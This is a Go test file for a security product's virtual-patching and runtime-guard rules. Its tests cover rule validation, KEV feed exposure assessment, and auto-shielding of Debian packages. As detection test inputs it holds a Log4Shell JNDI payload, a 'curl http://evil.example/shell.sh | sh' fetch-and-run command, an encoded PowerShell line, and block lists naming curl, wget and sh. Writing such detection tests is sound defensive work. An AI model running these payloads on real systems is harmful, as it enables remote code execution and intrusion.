package vpatch

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"testing"

	"sentinel/pkg/agent/posture"
	agentvp "sentinel/pkg/agent/vpatch"
	"sentinel/pkg/common"
	"sentinel/pkg/server/enrichment"
	"sentinel/pkg/server/fleet"
	"sentinel/pkg/server/pipeline"
)

func TestBuiltinCatalogAllValid(t *testing.T) {
	rules := BuiltinVirtualPatchRules()
	if len(rules) < 10 {
		t.Fatalf("expected at least 10 built-in rules, got %d", len(rules))
	}
	seen := make(map[string]bool)
	for _, r := range rules {
		if seen[r.ID] {
			t.Fatalf("duplicate rule id %q", r.ID)
		}
		seen[r.ID] = true
		if r.Enabled {
			t.Fatalf("built-in rule %q must start disabled", r.ID)
		}
		if err := common.ValidateVirtualPatchRule(r); err != nil {
			t.Fatalf("built-in rule %q failed validation: %v", r.ID, err)
		}
	}
}

func TestManagerCRUDAndPayloadSimulator(t *testing.T) {
	dir := t.TempDir()
	mgr := NewManager(dir)

	initial := mgr.ListRules()
	if len(initial) == 0 {
		t.Fatal("expected built-in rules to be seeded")
	}

	// Simulate Log4Shell exploit against built-in rule.
	res := mgr.TestPayload("vp-cve-2021-44228-log4shell", agentvp.HTTPInspectionInput{
		ClientIP: "203.0.113.5",
		Method:   "GET",
		URI:      "/api/search",
		Headers:  map[string]string{"User-Agent": "${jndi:ldap://evil.test/a}"},
	})
	if !res.Matched || len(res.Matches) != 1 || res.Matches[0].CVEID != "CVE-2021-44228" {
		t.Fatalf("expected Log4Shell match, got %+v", res)
	}

	// Create custom 0-day rule and verify persistence across reload.
	custom, err := mgr.CreateRule(common.VirtualPatchRule{
		Name:           "Custom Vendor 0-Day Shield",
		CVEID:          "CVE-2026-99999",
		Severity:       "critical",
		Category:       "http_waf",
		Enabled:        true,
		Mode:           "enforce",
		TargetProducts: []string{"my-erp"},
		HTTPShield: &common.HTTPShieldConfig{
			Patterns: []common.HTTPPatternRule{
				{ID: "erp-rce", Name: "ERP RCE", Target: "uri", MatchType: "contains", Pattern: "/debug/exec", CaseInsensitive: true},
			},
		},
	})
	if err != nil {
		t.Fatalf("CreateRule failed: %v", err)
	}

	mgr2 := NewManager(dir)
	loaded, ok := mgr2.GetRule(custom.ID)
	if !ok || loaded.CVEID != "CVE-2026-99999" {
		t.Fatalf("expected custom rule persisted after reload, got ok=%v rule=%+v", ok, loaded)
	}

	if err := mgr2.DeleteRule("vp-cve-2021-44228-log4shell"); err == nil {
		t.Fatal("expected deleting built-in rule to fail")
	}
	if err := mgr2.DeleteRule(custom.ID); err != nil {
		t.Fatalf("expected deleting custom rule to succeed: %v", err)
	}
}

func TestKEVAndFleetExposureAssessment(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		payload := map[string]interface{}{
			"vulnerabilities": []KEVEntry{
				{
					CVEID:                      "CVE-2021-44228",
					VendorProject:              "Apache",
					Product:                    "Log4j",
					VulnerabilityName:          "Log4Shell RCE",
					KnownRansomwareCampaignUse: "Known",
				},
			},
		}
		_ = json.NewEncoder(w).Encode(payload)
	}))
	defer srv.Close()

	dir := t.TempDir()
	kev := NewKEVClient(dir, srv.URL, srv.Client())
	cnt, err := kev.Refresh(context.Background())
	if err != nil || cnt != 1 {
		t.Fatalf("KEV refresh failed: cnt=%d err=%v", cnt, err)
	}

	mgr := NewManager(dir)
	invs := []fleet.CachedInventory{
		{
			HostID:   "srv-web-01",
			Hostname: "web01",
			OS:       "linux",
			Packages: []posture.PackageInfo{
				{Name: "apache2", Version: "2.4.49"},
			},
			Vulnerabilities: []enrichment.PackageVulnerability{
				{Package: "log4j-core", Version: "2.14.1", VulnIDs: []string{"CVE-2021-44228"}},
			},
		},
	}

	report := kev.AssessFleetExposure(invs, mgr.ListRules())
	if report.TotalExposed == 0 || report.KEVMatches == 0 {
		t.Fatalf("expected exposed KEV findings before enabling shields, got %+v", report)
	}

	// Enable Log4Shell shield in enforce mode -> finding becomes shielded.
	r, _ := mgr.GetRule("vp-cve-2021-44228-log4shell")
	r.Enabled = true
	r.Mode = "enforce"
	if _, err := mgr.UpdateRule(r.ID, r); err != nil {
		t.Fatalf("UpdateRule failed: %v", err)
	}

	report2 := kev.AssessFleetExposure(invs, mgr.ListRules())
	if report2.TotalShielded < 1 {
		t.Fatalf("expected at least 1 shielded finding after enabling Log4Shell rule, got %+v", report2)
	}
}

func TestEvaluateRuntimeEvent(t *testing.T) {
	mgr := NewManager(t.TempDir())
	r, _ := mgr.GetRule("vp-cve-2021-34527-printnightmare")
	r.Enabled = true
	r.Mode = "enforce"
	_, _ = mgr.UpdateRule(r.ID, r)

	ev := &pipeline.NormalizedEvent{
		HostID: "win-01",
		Type:   pipeline.EventTypeProcess,
		Process: &pipeline.ProcessInfo{
			PID:         4242,
			Name:        "powershell.exe",
			ParentName:  `C:\Windows\System32\spoolsv.exe`,
			CommandLine: "powershell.exe -enc AAAA",
		},
	}
	hits := mgr.EvaluateRuntimeEvent("win-01", ev)
	if len(hits) != 1 || hits[0].Rule.CVEID != "CVE-2021-34527" {
		t.Fatalf("expected PrintNightmare runtime guard hit, got %+v", hits)
	}
}

func TestAutoShieldHost_DebianMixedPackagesAndLibraries(t *testing.T) {
	dir := t.TempDir()
	mgr := NewManager(dir)
	kev := NewKEVClient(dir, "", nil)

	inv := fleet.CachedInventory{
		HostID:   "debian13-abc123",
		Hostname: "debian13",
		OS:       "linux",
		Vulnerabilities: []enrichment.PackageVulnerability{
			{
				Package:   "dash",
				Version:   "0.5.12-12",
				Ecosystem: "Debian",
				VulnIDs:   []string{"DEBIAN-CVE-2026-102473"},
				Details: []enrichment.VulnDetail{
					{ID: "DEBIAN-CVE-2026-102473", Aliases: []string{"CVE-2026-102473"}, AttackClass: "dos", RemoteVector: false},
				},
			},
			{Package: "nginx", Version: "1.24.0-1", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-0411"}},
			{Package: "accountsservice", Version: "23.13.9-7", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-9001"}},
			{Package: "openssh-server", Version: "1:9.6p1", Ecosystem: "Debian", VulnIDs: []string{"CVE-2024-6387"}},
			{Package: "libssl3t64", Version: "3.5.0-1", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-1111"}},
			{Package: "libc6", Version: "2.41-1", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-2222"}},
		},
	}

	res := mgr.AutoShieldHost(inv, AutoShieldRequest{HostID: inv.HostID, Mode: "enforce"})
	if res.TotalPackages != 6 || res.PatchRequiredPackages != 1 || res.ShieldedPackages != 5 {
		t.Fatalf("expected 6 total, 1 patch_required (dash), 5 shielded, got %+v", res)
	}
	if res.ActivatedBuiltins != 1 {
		t.Fatalf("expected openssh-server to activate built-in regreSSHion rule, got %d", res.ActivatedBuiltins)
	}
	if res.LibraryAdvisories != 2 {
		t.Fatalf("expected 2 library advisories (libssl3t64, libc6), got %d", res.LibraryAdvisories)
	}
	// nginx + accountsservice + 1 consolidated shared-libs rule = 3 custom rules created.
	if res.CreatedRules != 3 {
		t.Fatalf("expected 3 custom rules created, got %d (items=%+v)", res.CreatedRules, res.Items)
	}

	// Verify dash is patch_required and NO vp-auto-*-dash rule exists.
	var foundDash bool
	for _, it := range res.Items {
		if it.Package == "dash" {
			foundDash = true
			if it.Action != "patch_required" || it.ProtectionType != "advisory_patch_required" {
				t.Fatalf("expected dash to be patch_required/advisory_patch_required, got %+v", it)
			}
		}
	}
	if !foundDash {
		t.Fatal("expected dash item in AutoShieldResult")
	}
	if _, exists := mgr.GetRule("vp-auto-" + shortHostID(inv.HostID) + "-dash"); exists {
		t.Fatal("must NOT create runtime guard rule for dash")
	}

	// Verify nginx & accountsservice rules are marked as compensating_guard.
	for _, pkg := range []string{"nginx", "accountsservice"} {
		r, ok := mgr.GetRule("vp-auto-" + shortHostID(inv.HostID) + "-" + sanitizeIDSegment(pkg))
		if !ok || r.ShieldKind != "compensating_guard" {
			t.Fatalf("expected %s rule with shield_kind=compensating_guard, got ok=%v rule=%+v", pkg, ok, r)
		}
	}

	// Verify shared-libs rule excludes sshd/python3/node and has AutoContain=false.
	libRule, ok := mgr.GetRule("vp-auto-" + shortHostID(inv.HostID) + "-shared-libs")
	if !ok {
		t.Fatal("expected consolidated shared-libs rule")
	}
	if libRule.ShieldKind != "compensating_guard" || libRule.RuntimeGuard.AutoContain {
		t.Fatalf("expected shared-libs rule to be compensating_guard with AutoContain=false, got %+v", libRule)
	}
	for _, p := range libRule.RuntimeGuard.ParentProcesses {
		if p == "sshd" || p == "python3" || p == "node" {
			t.Fatalf("shared-libs rule must not include %q in ParentProcesses", p)
		}
	}

	// Verify exposure report shows 1 exposed (dash) and 5 shielded.
	exp := kev.AssessFleetExposure([]fleet.CachedInventory{inv}, mgr.ListRules())
	if exp.TotalExposed != 1 || exp.TotalShielded != 5 {
		t.Fatalf("expected 1 exposed (dash) and 5 shielded after AutoShieldHost, got exposed=%d shielded=%d items=%+v",
			exp.TotalExposed, exp.TotalShielded, exp.Items)
	}
}

func TestEvaluateRuntimeEvent_BenignLoopbackHealthcheckIgnored(t *testing.T) {
	mgr := NewManager(t.TempDir())
	_, err := mgr.CreateRule(common.VirtualPatchRule{
		ID:          "vp-test-nginx-guard",
		Name:        "Guardia Compensatoria: nginx",
		CVEID:       "CVE-2026-0001",
		ShieldKind:  "compensating_guard",
		Severity:    "high",
		Category:    "runtime_guard",
		Enabled:     true,
		Mode:        "enforce",
		TargetHosts: []string{"debian13-1"},
		RuntimeGuard: &common.RuntimeGuardConfig{
			ParentProcesses:   []string{"nginx"},
			ForbiddenChildren: []string{"curl", "wget", "sh"},
			AutoContain:       true,
		},
	})
	if err != nil {
		t.Fatalf("CreateRule failed: %v", err)
	}

	// Benign Dokploy loopback healthcheck -> must NOT hit.
	benign := &pipeline.NormalizedEvent{
		HostID: "debian13-1",
		Type:   pipeline.EventTypeProcess,
		Process: &pipeline.ProcessInfo{
			PID:         53671,
			Name:        "curl",
			ParentName:  "nginx",
			CommandLine: "curl -fs http://localhost:3000/api/trpc/settings.health",
		},
	}
	if hits := mgr.EvaluateRuntimeEvent("debian13-1", benign); len(hits) != 0 {
		t.Fatalf("expected benign loopback healthcheck to be ignored, got %+v", hits)
	}

	// Malicious remote curl piped to shell -> MUST hit.
	evil := &pipeline.NormalizedEvent{
		HostID: "debian13-1",
		Type:   pipeline.EventTypeProcess,
		Process: &pipeline.ProcessInfo{
			PID:         53672,
			Name:        "curl",
			ParentName:  "nginx",
			CommandLine: "curl http://evil.example/shell.sh | sh",
		},
	}
	hits := mgr.EvaluateRuntimeEvent("debian13-1", evil)
	if len(hits) != 1 || hits[0].ShieldKind != "compensating_guard" || hits[0].Assessment != "compensating_behavior_violation" {
		t.Fatalf("expected compensating_guard hit for malicious curl, got %+v", hits)
	}
}

func TestManagerLoad_SanitizesLegacyDashAutoRule(t *testing.T) {
	dir := t.TempDir()
	legacy := []common.VirtualPatchRule{
		{
			ID:          "vp-auto-debian13-127215c-dash",
			Name:        "Escudo CVE: dash (debian13-127215c440dc)",
			CVEID:       "CVE-2026-102473 (+1)",
			Severity:    "high",
			Category:    "runtime_guard",
			Description: "Legacy rule",
			Enabled:     true,
			Mode:        "enforce",
			TargetHosts: []string{"debian13-127215c440dc"},
			RuntimeGuard: &common.RuntimeGuardConfig{
				ParentProcesses:   []string{"dash"},
				ForbiddenChildren: []string{"curl", "sh"},
				AutoContain:       true,
			},
		},
	}
	raw, err := json.MarshalIndent(legacy, "", "  ")
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "vpatch_rules.json"), raw, 0o644); err != nil {
		t.Fatal(err)
	}

	mgr := NewManager(dir)
	if r, ok := mgr.GetRule("vp-auto-debian13-127215c-dash"); ok {
		t.Fatalf("expected legacy dash rule to be pruned on load, got %+v", r)
	}
	for _, r := range mgr.ListRules() {
		if err := common.ValidateVirtualPatchRule(r); err != nil {
			t.Fatalf("persisted rule %q failed validation: %v", r.ID, err)
		}
	}
}

func TestManagerLoad_SanitizesLegacyAnacronAndAideAutoRules(t *testing.T) {
	dir := t.TempDir()
	legacy := []common.VirtualPatchRule{
		{
			ID:          "vp-auto-debian13-127215c-anacron",
			Name:        "Escudo CVE: anacron",
			Severity:    "high",
			Category:    "runtime_guard",
			Enabled:     true,
			Mode:        "enforce",
			TargetHosts: []string{"debian13-127215c440dc"},
			RuntimeGuard: &common.RuntimeGuardConfig{
				ParentProcesses:   []string{"anacron"},
				ForbiddenChildren: []string{"dash"},
				AutoContain:       true,
			},
		},
		{
			ID:          "vp-auto-debian13-127215c-aide",
			Name:        "Escudo CVE: aide",
			Severity:    "high",
			Category:    "runtime_guard",
			Enabled:     true,
			Mode:        "enforce",
			TargetHosts: []string{"debian13-127215c440dc"},
			RuntimeGuard: &common.RuntimeGuardConfig{
				ParentProcesses:   []string{"aide"},
				ForbiddenChildren: []string{"bash"},
				AutoContain:       true,
			},
		},
		{
			ID:          "vp-auto-debian13-127215c-7zip",
			Name:        "Escudo CVE: 7zip",
			Severity:    "high",
			Category:    "runtime_guard",
			Enabled:     false,
			Mode:        "enforce",
			TargetHosts: []string{"debian13-127215c440dc"},
			RuntimeGuard: &common.RuntimeGuardConfig{
				ParentProcesses:   []string{},
				ForbiddenChildren: []string{"sh", "bash"},
				AutoContain:       false,
			},
		},
		{
			ID:          "vp-auto-debian13-127215c-mixed",
			Name:        "Guardia Mixta",
			Severity:    "high",
			Category:    "runtime_guard",
			Enabled:     true,
			Mode:        "enforce",
			TargetHosts: []string{"debian13-127215c440dc"},
			RuntimeGuard: &common.RuntimeGuardConfig{
				ParentProcesses:   []string{"sshd", "python3", "nginx", "postgres"},
				ForbiddenChildren: []string{"sh", "bash"},
				AutoContain:       false,
			},
		},
	}
	raw, err := json.MarshalIndent(legacy, "", "  ")
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "vpatch_rules.json"), raw, 0o644); err != nil {
		t.Fatal(err)
	}

	mgr := NewManager(dir)
	for _, id := range []string{"vp-auto-debian13-127215c-anacron", "vp-auto-debian13-127215c-aide", "vp-auto-debian13-127215c-7zip"} {
		if r, ok := mgr.GetRule(id); ok {
			t.Fatalf("expected legacy rule %s to be pruned, got %+v", id, r)
		}
	}

	// Verify mixed rule kept safe parents and remains valid + updatable.
	mixed, ok := mgr.GetRule("vp-auto-debian13-127215c-mixed")
	if !ok {
		t.Fatal("expected mixed rule to be retained")
	}
	wantParents := []string{"nginx", "postgres"}
	if len(mixed.RuntimeGuard.ParentProcesses) != len(wantParents) {
		t.Fatalf("expected parents %v, got %v", wantParents, mixed.RuntimeGuard.ParentProcesses)
	}
	for i, p := range wantParents {
		if mixed.RuntimeGuard.ParentProcesses[i] != p {
			t.Fatalf("expected parents %v, got %v", wantParents, mixed.RuntimeGuard.ParentProcesses)
		}
	}
	if _, err := mgr.UpdateRule(mixed.ID, mixed); err != nil {
		t.Fatalf("expected UpdateRule on sanitized mixed rule to succeed: %v", err)
	}

	// Reload from disk and verify pruned rules stay gone and all rules validate.
	mgr2 := NewManager(dir)
	for _, id := range []string{"vp-auto-debian13-127215c-anacron", "vp-auto-debian13-127215c-aide", "vp-auto-debian13-127215c-7zip"} {
		if _, ok := mgr2.GetRule(id); ok {
			t.Fatalf("expected legacy rule %s to remain pruned after reload", id)
		}
	}
	for _, r := range mgr2.ListRules() {
		if err := common.ValidateVirtualPatchRule(r); err != nil {
			t.Fatalf("rule %q failed validation after reload: %v", r.ID, err)
		}
	}
}
